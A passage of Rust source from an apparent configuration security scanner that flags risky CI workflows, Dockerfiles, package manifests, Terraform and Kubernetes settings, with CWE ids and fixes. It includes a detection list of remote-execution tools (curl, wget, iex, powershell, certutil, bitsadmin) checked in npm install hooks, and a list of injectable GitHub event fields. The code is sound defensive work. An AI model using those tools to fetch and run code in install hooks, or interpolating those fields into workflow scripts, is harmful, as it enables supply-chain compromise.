        let stripped = strip_yaml_inline_comment(line);
        let trimmed = stripped.trim();
        if trimmed.is_empty() {
            continue;
        }
        let indent = stripped
            .bytes()
            .take_while(|b| *b == b' ' || *b == b'\t')
            .count();
        let lower = trimmed.to_ascii_lowercase();
        if indent == 0 && lower.starts_with("on:") {
            if lower.contains("pull_request_target") {
                return true;
            }
            in_on_block = true;
            on_indent = indent;
            continue;
        }
        if in_on_block {
            if indent <= on_indent {
                in_on_block = false;
            } else if lower.starts_with("pull_request_target:")
                || lower == "pull_request_target"
                || lower == "- pull_request_target"
                || lower.starts_with("- pull_request_target:")
            {
                return true;
            }
        }
    }
    false
}

fn is_full_commit_sha(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn inspect_github_workflow(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let has_pr_target = workflow_has_pr_target_trigger(content);
    let mut run_block_indent: Option<usize> = None;
    let mut in_checkout_with_indent: Option<usize> = None;
    let mut current_step_is_checkout = false;

    for (idx, line) in content.lines().enumerate() {
        let stripped = strip_yaml_inline_comment(line);
        let indent = stripped
            .bytes()
            .take_while(|b| *b == b' ' || *b == b'\t')
            .count();
        let trimmed = stripped.trim();
        let lower = trimmed.to_ascii_lowercase();
        if trimmed.is_empty() {
            continue;
        }

        if let Some(wi) = in_checkout_with_indent {
            if indent <= wi {
                in_checkout_with_indent = None;
            }
        }

        let mut in_run_line = false;
        if let Some(base_indent) = run_block_indent {
            if indent > base_indent {
                in_run_line = true;
            } else {
                run_block_indent = None;
            }
        }
        if !in_run_line {
            let key_part = trimmed.strip_prefix("- ").unwrap_or(trimmed);
            if trimmed.starts_with("- ") {
                current_step_is_checkout = false;
                in_checkout_with_indent = None;
            }
            if let Some(rest) = key_part.strip_prefix("run:") {
                let rhs = rest.trim();
                let key_indent = indent + usize::from(trimmed.starts_with("- ")) * 2;
                if matches!(rhs, "|" | ">" | "|-" | ">-" | "|+" | ">+") || rhs.is_empty() {
                    run_block_indent = Some(key_indent);
                } else {
                    in_run_line = true;
                }
            }
            if key_part.to_ascii_lowercase().starts_with("uses:")
                && key_part.to_ascii_lowercase().contains("actions/checkout")
            {
                current_step_is_checkout = true;
            } else if current_step_is_checkout && key_part.starts_with("with:") {
                in_checkout_with_indent = Some(indent);
            }
        }

        if has_pr_target
            && (in_checkout_with_indent.is_some() || lower.starts_with("ref:"))
            && (lower.contains("github.event.pull_request.head.")
                || lower.contains("github.head_ref"))
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-002".to_string(),
                cwe: "CWE-94".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::Critical,
                area: "ci-cd".to_string(),
                title: "GitHub Actions pull_request_target checks out untrusted PR head".to_string(),
                remediation: "Avoid checking out PR head code in pull_request_target workflows or isolate into unprivileged workflow_run.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }

        const UNTRUSTED_EXPR_FRAGMENTS: &[&str] = &[
            "github.head_ref",
            "github.event.issue.title",
            "github.event.issue.body",
            "github.event.pull_request.title",
            "github.event.pull_request.body",
            "github.event.pull_request.head.ref",
            "github.event.pull_request.head.label",
            "github.event.comment.body",
            "github.event.discussion.title",
            "github.event.discussion.body",
            "github.event.review.body",
            "github.event.review_comment.body",
            "github.event.head_commit.message",
            "github.event.head_commit.author.name",
            "github.event.head_commit.author.email",
            "github.event.inputs.",
            "github.event.pages.",
        ];
        let has_untrusted_commit_msg =
            lower.contains("github.event.commits") && lower.contains(".message");
        let has_untrusted_inputs =
            lower.contains("${{") && lower.contains("inputs.") && !lower.contains("env.");
        if in_run_line
            && lower.contains("${{")
            && (UNTRUSTED_EXPR_FRAGMENTS.iter().any(|f| lower.contains(f))
                || has_untrusted_commit_msg
                || has_untrusted_inputs)
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-002B".to_string(),
                cwe: "CWE-78".to_string(),
                owasp: "A03:2021-Injection".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "Untrusted GitHub event expression may enable workflow script injection".to_string(),
                remediation: "Pass untrusted event fields through an intermediate `env:` variable instead of direct `${{ ... }}` interpolation in `run:`.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }

        if lower.starts_with("permissions:") && lower.contains("write-all") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-004".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A01:2021-Broken Access Control".to_string(),
                severity: Severity::High,
                area: "ci-cd".to_string(),
                title: "GitHub Actions workflow requests `permissions: write-all`".to_string(),
                remediation: "Scope GITHUB_TOKEN permissions explicitly to least privilege (e.g. `contents: read`).".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.to_string(),
            });
        }

        let uses_rhs = lower
            .strip_prefix("- uses:")
            .or_else(|| lower.strip_prefix("uses:"))
            .map(str::trim)
            .map(|v| v.trim_matches('"').trim_matches('\''));
        if let Some(target) = uses_rhs {
            if target.starts_with("./") || target.starts_with("../") {
                continue;
            }
            if let Some((_, ref_part)) = target.rsplit_once('@') {
                if !is_full_commit_sha(ref_part) {
                    let is_branch_or_latest = matches!(
                        ref_part,
                        "main" | "master" | "head" | "latest" | "develop" | "dev"
                    );
                    let (sev, title) = if is_branch_or_latest {
                        (
                            Severity::Medium,
                            "GitHub Action pinned to mutable branch or @latest tag",
                        )
                    } else {
                        (
                            Severity::Low,
                            "GitHub Action pinned to mutable version tag instead of commit SHA",
                        )
                    };
                    out.push(SecurityPostureFinding {
                        id: "POSTURE-003".to_string(),
                        cwe: "CWE-829".to_string(),
                        owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                        severity: sev,
                        area: "supply-chain".to_string(),
                        title: title.to_string(),
                        remediation: "Pin third-party GitHub Actions to an immutable full 40-character commit SHA.".to_string(),
                        file: rel.to_string(),
                        line: Some(idx + 1),
                        evidence: trimmed.to_string(),
                    });
                }
            }
        }
    }
}

fn inspect_dockerfile(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let mut saw_from = false;
    let mut stage_has_non_root_user = false;
    let mut stage_name = String::from("default");
    let mut last_from_line = None;
    let mut last_root_user_line = None;

    for (idx, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let upper = trimmed.to_ascii_uppercase();
        if let Some(rest) = upper.strip_prefix("FROM ") {
            saw_from = true;
            stage_has_non_root_user = false;
            last_root_user_line = None;
            last_from_line = Some(idx + 1);
            let tokens: Vec<&str> = rest
                .split_whitespace()
                .filter(|t| !t.starts_with("--"))
                .collect();
            let image_ref = tokens.first().copied().unwrap_or("");
            stage_name = if let Some(as_pos) = tokens.iter().position(|t| *t == "AS") {
                tokens
                    .get(as_pos + 1)
                    .copied()
                    .unwrap_or("stage")
                    .to_ascii_lowercase()
            } else {
                image_ref.to_ascii_lowercase()
            };
            if image_ref.ends_with(":LATEST") {
                out.push(SecurityPostureFinding {
                    id: "POSTURE-005A".to_string(),
                    cwe: "CWE-829".to_string(),
                    owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                    severity: Severity::Medium,
                    area: "container".to_string(),
                    title: "Dockerfile uses mutable :latest base image tag".to_string(),
                    remediation:
                        "Pin base images to a specific version tag or immutable SHA256 digest."
                            .to_string(),
                    file: rel.to_string(),
                    line: Some(idx + 1),
                    evidence: trimmed.to_string(),
                });
            }
            continue;
        }
        if let Some(rest) = upper.strip_prefix("USER ") {
            let user_spec = rest
                .split('#')
                .next()
                .unwrap_or("")
                .split_whitespace()
                .next()
                .unwrap_or("");
            let user_part = user_spec.split(':').next().unwrap_or("");
            if user_part == "ROOT" || user_part == "0" {
                stage_has_non_root_user = false;
                last_root_user_line = Some(idx + 1);
            } else if !user_part.is_empty() {
                stage_has_non_root_user = true;
                last_root_user_line = None;
            }
        }
        if upper.starts_with("ADD HTTP://") || upper.starts_with("ADD HTTPS://") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-005B".to_string(),
                cwe: "CWE-494".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::High,
                area: "container".to_string(),
                title: "Dockerfile uses remote ADD URL without checksum verification".to_string(),
                remediation: "Download artifacts via curl/wget over HTTPS and verify SHA256 checksums before use.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.to_string(),
            });
        }
    }

    if saw_from && !stage_has_non_root_user {
        let title = if last_root_user_line.is_some() {
            "Dockerfile final stage reverts to root USER"
        } else {
            "Dockerfile final stage does not drop privileges to a non-root USER"
        };
        out.push(SecurityPostureFinding {
            id: "POSTURE-005".to_string(),
            cwe: "CWE-250".to_string(),
            owasp: "A05:2021-Security Misconfiguration".to_string(),
            severity: Severity::Medium,
            area: "container".to_string(),
            title: title.to_string(),
            remediation: "Create a dedicated non-root user and add `USER <nonroot>` in the final build stage before ENTRYPOINT/CMD.".to_string(),
            file: rel.to_string(),
            line: last_root_user_line.or(last_from_line),
            evidence: format!("Final stage '{stage_name}' in {rel} runs as root"),
        });
    }
}

fn inspect_docker_compose(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let trimmed = strip_yaml_inline_comment(line).trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.contains("privileged: true") || lower.contains("/var/run/docker.sock") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-009".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::Critical,
                area: "container".to_string(),
                title: "Docker Compose grants host-equivalent container privileges".to_string(),
                remediation: "Avoid privileged: true and docker.sock mounts; grant only minimal Linux capabilities.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.to_string(),
            });
        }
    }
}

fn inspect_android_manifest(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.contains("usesCleartextTraffic=\"true\"") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-007A".to_string(),
                cwe: "CWE-319".to_string(),
                owasp: "A02:2021-Cryptographic Failures".to_string(),
                severity: Severity::High,
                area: "mobile-manifest".to_string(),
                title: "AndroidManifest enables cleartext HTTP traffic".to_string(),
                remediation: "Set android:usesCleartextTraffic=\"false\" and use network_security_config for localhost dev only.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.to_string(),
            });
        }
        if trimmed.contains("android:debuggable=\"true\"") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-007B".to_string(),
                cwe: "CWE-489".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::Critical,
                area: "mobile-manifest".to_string(),
                title: "AndroidManifest hardcodes android:debuggable=\"true\"".to_string(),
                remediation: "Remove android:debuggable from manifest so release builds are never debuggable.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.to_string(),
            });
        }
    }
}

fn inspect_info_plist(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let lines: Vec<&str> = content.lines().collect();
    let mut in_comment = false;
    let is_plist_true = |s: &str| s.contains("<true/>") || s.contains("<true />");
    let is_plist_false = |s: &str| s.contains("<false/>") || s.contains("<false />");

    for (idx, raw) in lines.iter().enumerate() {
        let trimmed = raw.trim();
        if in_comment {
            if trimmed.contains("-->") {
                in_comment = false;
            }
            continue;
        }
        if trimmed.starts_with("<!--") {
            if !trimmed.contains("-->") {
                in_comment = true;
            }
            continue;
        }
        if !trimmed.contains("NSAllowsArbitraryLoads") {
            continue;
        }
        if is_plist_true(trimmed) {
            out.push(SecurityPostureFinding {
                id: "POSTURE-008".to_string(),
                cwe: "CWE-295".to_string(),
                owasp: "A02:2021-Cryptographic Failures".to_string(),
                severity: Severity::High,
                area: "mobile-manifest".to_string(),
                title: "iOS/macOS Info.plist relaxes App Transport Security (NSAllowsArbitraryLoads=true)".to_string(),
                remediation: "Set NSAllowsArbitraryLoads to <false/> or scope exceptions strictly to local networking.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.to_string(),
            });
            continue;
        }
        if is_plist_false(trimmed) {
            continue;
        }
        // Look ahead to the next non-empty, non-comment line for the plist boolean value.
        let mut next_comment = false;
        for next_raw in lines.iter().skip(idx + 1) {
            let next = next_raw.trim();
            if next_comment {
                if next.contains("-->") {
                    next_comment = false;
                }
                continue;
            }
            if next.is_empty() {
                continue;
            }
            if next.starts_with("<!--") {
                if !next.contains("-->") {
                    next_comment = true;
                }
                continue;
            }
            if is_plist_true(next) {
                out.push(SecurityPostureFinding {
                    id: "POSTURE-008".to_string(),
                    cwe: "CWE-295".to_string(),
                    owasp: "A02:2021-Cryptographic Failures".to_string(),
                    severity: Severity::High,
                    area: "mobile-manifest".to_string(),
                    title: "iOS/macOS Info.plist relaxes App Transport Security (NSAllowsArbitraryLoads=true)".to_string(),
                    remediation: "Set NSAllowsArbitraryLoads to <false/> or scope exceptions strictly to local networking.".to_string(),
                    file: rel.to_string(),
                    line: Some(idx + 1),
                    evidence: format!("{trimmed} {next}"),
                });
            }
            break;
        }
    }
}

fn is_non_local_http_url(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    lower.contains("http://")
        && !lower.contains("localhost")
        && !lower.contains("127.0.0.1")
        && !lower.contains("::1")
        && !lower.contains("0.0.0.0")
}

fn inspect_package_json(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let Ok(val) = serde_json::from_str::<serde_json::Value>(content) else {
        return;
    };
    let Some(obj) = val.as_object() else {
        return;
    };

    // Inspect dependency and registry URLs only — skip metadata fields (homepage, repository, bugs, author, funding).
    let dep_sections = [
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
        "overrides",
        "resolutions",
    ];
    for section in dep_sections {
        if let Some(map) = obj.get(section).and_then(|v| v.as_object()) {
            for (pkg, spec) in map {
                if let Some(s) = spec.as_str() {
                    if is_non_local_http_url(s) {
                        out.push(SecurityPostureFinding {
                            id: "POSTURE-006".to_string(),
                            cwe: "CWE-494".to_string(),
                            owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                            severity: Severity::Medium,
                            area: "supply-chain".to_string(),
                            title: "package.json dependency references plaintext http:// URL"
                                .to_string(),
                            remediation:
                                "Switch package dependency URLs to HTTPS with integrity hashes."
                                    .to_string(),
                            file: rel.to_string(),
                            line: None,
                            evidence: format!("{section}.{pkg}: {s}").chars().take(120).collect(),
                        });
                    }
                }
            }
        }
    }
    if let Some(reg) = obj
        .get("publishConfig")
        .and_then(|p| p.get("registry"))
        .and_then(|r| r.as_str())
    {
        if is_non_local_http_url(reg) {
            out.push(SecurityPostureFinding {
                id: "POSTURE-006".to_string(),
                cwe: "CWE-494".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::High,
                area: "supply-chain".to_string(),
                title: "package.json publishConfig.registry uses plaintext http://".to_string(),
                remediation: "Use an HTTPS npm registry URL.".to_string(),
                file: rel.to_string(),
                line: None,
                evidence: format!("publishConfig.registry: {reg}")
                    .chars()
                    .take(120)
                    .collect(),
            });
        }
    }

    // Flag risky lifecycle scripts (preinstall / install / postinstall)
    const RISKY_SCRIPT_TOKENS: &[&str] = &[
        "curl ",
        "wget ",
        "invoke-expression",
        "iex ",
        "iwr ",
        "powershell",
        "bash -c",
        "sh -c",
        "cmd /c",
        "node -e",
        "python -c",
        "eval ",
        "base64",
        "certutil",
        "bitsadmin",
        "chmod +x",
        "chmod 777",
        "http://",
    ];
    if let Some(scripts) = obj.get("scripts").and_then(|v| v.as_object()) {
        for hook in ["preinstall", "install", "postinstall"] {
            if let Some(cmd) = scripts.get(hook).and_then(|v| v.as_str()) {
                let lower = cmd.to_ascii_lowercase();
                if RISKY_SCRIPT_TOKENS.iter().any(|t| lower.contains(t)) {
                    out.push(SecurityPostureFinding {
                        id: "POSTURE-006S".to_string(),
                        cwe: "CWE-829".to_string(),
                        owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                        severity: Severity::High,
                        area: "supply-chain".to_string(),
                        title: format!("package.json `{hook}` script executes risky shell/network command"),
                        remediation: "Audit lifecycle install scripts closely and avoid downloading or executing remote code during npm install.".to_string(),
                        file: rel.to_string(),
                        line: None,
                        evidence: format!("{hook}: {cmd}").chars().take(120).collect(),
                    });
                }
            }
        }
    }
}

fn rc_file_has_credentials(base: &str, content: &str) -> bool {
    for line in content.lines() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') || t.starts_with(';') {
            continue;
        }
        let lower = t.to_ascii_lowercase();
        match base {
            ".npmrc" => {
                if (lower.contains("_authtoken=")
                    || lower.contains("_auth=")
                    || lower.contains("_password="))
                    && !lower.contains("${")
                {
                    return true;
                }
            }
            ".pypirc" => {
                if let Some((k, v)) = t.split_once('=') {
                    let kl = k.trim().to_ascii_lowercase();
                    let val = v.trim();
                    if (kl == "password" || kl == "token")
                        && !val.is_empty()
                        && !val.starts_with('$')
                    {
                        return true;
                    }
                }
            }
            ".netrc" if lower.contains("password ") => {
                return true;
            }
            _ => {}
        }
    }
    false
}

fn env_has_non_empty_secret(content: &str) -> bool {
    for line in content.lines() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let body = t.strip_prefix("export ").unwrap_or(t);
        if let Some((k, v)) = body.split_once('=') {
            let kl = k.trim().to_ascii_lowercase();
            let val = v.trim().trim_matches('"').trim_matches('\'');
            let is_secret_key = kl.contains("secret")
                || kl.contains("token")
                || kl.contains("key")
                || kl.contains("password")
                || kl.contains("dsn")
                || kl.contains("auth")
                || kl.contains("credential")
                || kl.contains("private")
                || kl.contains("webhook");
            let looks_placeholder = val.is_empty()
                || val.starts_with('<')
                || val.starts_with('$')
                || val.contains("your_")
                || val.contains("your-")
                || val.contains("changeme")
                || val.contains("example")
                || val.contains("placeholder")
                || val == "xxx";
            if is_secret_key && !looks_placeholder && val.len() >= 8 {
                return true;
            }
        }
    }
    false
}

fn inspect_requirements_txt(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') || t.starts_with('-') {
            continue;
        }
        if t.contains("http://") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-006B".to_string(),
                cwe: "CWE-494".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::High,
                area: "supply-chain".to_string(),
                title: "requirements.txt downloads dependency over plaintext http://".to_string(),
                remediation: "Switch dependency source URL to HTTPS with hash pinning.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: t.chars().take(120).collect(),
            });
        } else if !t.contains("==") && !t.contains('@') {
            out.push(SecurityPostureFinding {
                id: "POSTURE-006C".to_string(),
                cwe: "CWE-1104".to_string(),
                owasp: "A06:2021-Vulnerable and Outdated Components".to_string(),
                severity: Severity::Low,
                area: "supply-chain".to_string(),
                title: "Unpinned Python dependency in requirements.txt".to_string(),
                remediation:
                    "Pin exact versions (pkg==x.y.z) or use a lockfile for reproducible builds."
                        .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: t.chars().take(120).collect(),
            });
        }
    }
}

fn inspect_cargo_toml(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let lines: Vec<&str> = content.lines().collect();
    for (idx, raw) in lines.iter().enumerate() {
        let t = raw.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let code_part = t.split('#').next().unwrap_or("").trim();
        if code_part.contains("git = \"http://") || code_part.contains("git = 'http://") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-006D".to_string(),
                cwe: "CWE-494".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::High,
                area: "supply-chain".to_string(),
                title: "Cargo.toml git dependency uses plaintext http://".to_string(),
                remediation: "Use HTTPS and pin an explicit `rev = \"<commit-sha>\"`.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code_part.chars().take(120).collect(),
            });
        } else if code_part.contains("git = \"https://")
            || code_part.contains("git = 'https://")
            || code_part.contains("git = \"ssh://")
            || code_part.contains("git = \"git://")
        {
            let has_inline_rev = code_part.contains("rev =") || code_part.contains("rev=");
            let has_table_rev = if !code_part.contains('{') {
                lines
                    .iter()
                    .skip(idx + 1)
                    .take_while(|l| {
                        let lt = l.trim();
                        !lt.is_empty() && !lt.starts_with('[')
                    })
                    .any(|l| {
                        let lt = l.split('#').next().unwrap_or("").trim();
                        lt.starts_with("rev =") || lt.starts_with("rev=")
                    })
            } else {
                false
            };
            if !has_inline_rev && !has_table_rev {
                out.push(SecurityPostureFinding {
                    id: "POSTURE-006F".to_string(),
                    cwe: "CWE-829".to_string(),
                    owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                    severity: Severity::Medium,
                    area: "supply-chain".to_string(),
                    title: "Cargo.toml git dependency is not pinned to an immutable `rev` commit SHA".to_string(),
                    remediation: "Pin git dependencies with `rev = \"<full-commit-sha>\"` instead of relying on HEAD, branch, or mutable tags.".to_string(),
                    file: rel.to_string(),
                    line: Some(idx + 1),
                    evidence: code_part.chars().take(120).collect(),
                });
            }
        } else if code_part.ends_with("= \"*\"") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-006E".to_string(),
                cwe: "CWE-1104".to_string(),
                owasp: "A06:2021-Vulnerable and Outdated Components".to_string(),
                severity: Severity::Medium,
                area: "supply-chain".to_string(),
                title: "Cargo.toml uses wildcard '*' dependency version".to_string(),
                remediation: "Specify an explicit SemVer range instead of '*'.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code_part.chars().take(120).collect(),
            });
        }
    }
}

fn inspect_terraform(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') || t.starts_with("//") {
            continue;
        }
        let code = t.split('#').next().unwrap_or("").trim();
        let lower = code.to_ascii_lowercase();
        if (lower.contains("cidr_blocks") || lower.contains("ipv6_cidr_blocks"))
            && (lower.contains("0.0.0.0/0") || lower.contains("::/0"))
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-011A".to_string(),
                cwe: "CWE-732".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::High,
                area: "iac-terraform".to_string(),
                title: "Terraform security rule permits unrestricted 0.0.0.0/0 or ::/0 CIDR"
                    .to_string(),
                remediation: "Restrict ingress CIDR blocks to minimal trusted IP ranges."
                    .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code.chars().take(120).collect(),
            });
        }
        if lower.contains("public-read") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-011B".to_string(),
                cwe: "CWE-732".to_string(),
                owasp: "A01:2021-Broken Access Control".to_string(),
                severity: Severity::High,
                area: "iac-terraform".to_string(),
                title: "Terraform storage ACL grants public-read/public-read-write access"
                    .to_string(),
                remediation:
                    "Set private ACLs and block public access at the bucket/account level."
                        .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code.chars().take(120).collect(),
            });
        }
        if lower.contains("publicly_accessible") && lower.contains("true") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-011C".to_string(),
                cwe: "CWE-732".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::High,
                area: "iac-terraform".to_string(),
                title: "Terraform resource sets publicly_accessible = true".to_string(),
                remediation: "Keep databases and internal resources in private subnets with publicly_accessible = false.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code.chars().take(120).collect(),
            });
        }
        if (lower.contains("storage_encrypted") || lower.starts_with("encrypted"))
            && lower.contains("false")
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-011D".to_string(),
                cwe: "CWE-311".to_string(),
                owasp: "A02:2021-Cryptographic Failures".to_string(),
                severity: Severity::Medium,
                area: "iac-terraform".to_string(),
                title: "Terraform resource disables encryption at rest".to_string(),
                remediation: "Enable encryption at rest using managed KMS keys.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code.chars().take(120).collect(),
            });
        }
        if lower.contains("http_tokens") && lower.contains("optional") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-011E".to_string(),
                cwe: "CWE-918".to_string(),
                owasp: "A10:2021-Server-Side Request Forgery (SSRF)".to_string(),
                severity: Severity::Medium,
                area: "iac-terraform".to_string(),
                title: "Terraform metadata_options allows IMDSv1 (http_tokens = optional)"
                    .to_string(),
                remediation: "Enforce IMDSv2 by setting http_tokens = \"required\".".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: code.chars().take(120).collect(),
            });
        }
    }
}

fn inspect_k8s_helm(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    for (idx, line) in content.lines().enumerate() {
        let trimmed = strip_yaml_inline_comment(line).trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.starts_with("privileged:") && lower.contains("true") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012A".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::Critical,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm container runs with privileged: true".to_string(),
                remediation:
                    "Set securityContext.privileged: false and drop unnecessary Linux capabilities."
                        .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if (lower.starts_with("hostnetwork:")
            || lower.starts_with("hostpid:")
            || lower.starts_with("hostipc:"))
            && lower.contains("true")
        {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012B".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::High,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm manifest enables host namespace sharing".to_string(),
                remediation: "Disable hostNetwork, hostPID, and hostIPC unless strictly required."
                    .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower == "runasuser: 0" || lower == "runasnonroot: false" {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012C".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::High,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm workload allows running as root".to_string(),
                remediation: "Set runAsNonRoot: true and a non-zero runAsUser.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.starts_with("allowprivilegeescalation:") && lower.contains("true") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012D".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::High,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm container sets allowPrivilegeEscalation: true".to_string(),
                remediation: "Set allowPrivilegeEscalation: false in securityContext.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.starts_with("hostpath:") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012E".to_string(),
                cwe: "CWE-250".to_string(),
                owasp: "A05:2021-Security Misconfiguration".to_string(),
                severity: Severity::Medium,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm manifest mounts hostPath volume".to_string(),
                remediation: "Prefer PersistentVolumeClaims, emptyDir, or projected volumes over hostPath mounts.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.starts_with("image:") && lower.trim_end().ends_with(":latest") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012F".to_string(),
                cwe: "CWE-829".to_string(),
                owasp: "A08:2021-Software and Data Integrity Failures".to_string(),
                severity: Severity::Medium,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm manifest uses mutable :latest container image tag"
                    .to_string(),
                remediation: "Pin container images to immutable version tags or SHA256 digests."
                    .to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
        if lower.starts_with("automountserviceaccounttoken:") && lower.contains("true") {
            out.push(SecurityPostureFinding {
                id: "POSTURE-012G".to_string(),
                cwe: "CWE-269".to_string(),
                owasp: "A01:2021-Broken Access Control".to_string(),
                severity: Severity::Low,
                area: "iac-k8s".to_string(),
                title: "Kubernetes/Helm manifest explicitly automounts service account token".to_string(),
                remediation: "Set automountServiceAccountToken: false unless the pod must call the Kubernetes API.".to_string(),
                file: rel.to_string(),
                line: Some(idx + 1),
                evidence: trimmed.chars().take(120).collect(),
            });
        }
    }
}

fn inspect_gitignore(rel: &str, content: &str, out: &mut Vec<SecurityPostureFinding>) {
    let entries: Vec<&str> = content
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with('!'))
        .collect();
    let covers_env = entries.iter().any(|e| {
        let l = e.to_ascii_lowercase();
        l == ".env" || l == ".env*" || l == "/.env" || l == "**/.env"
    });
    let covers_key = entries.iter().any(|e| {
        let l = e.to_ascii_lowercase();
        l == "*.key" || l == "**/*.key"
    });
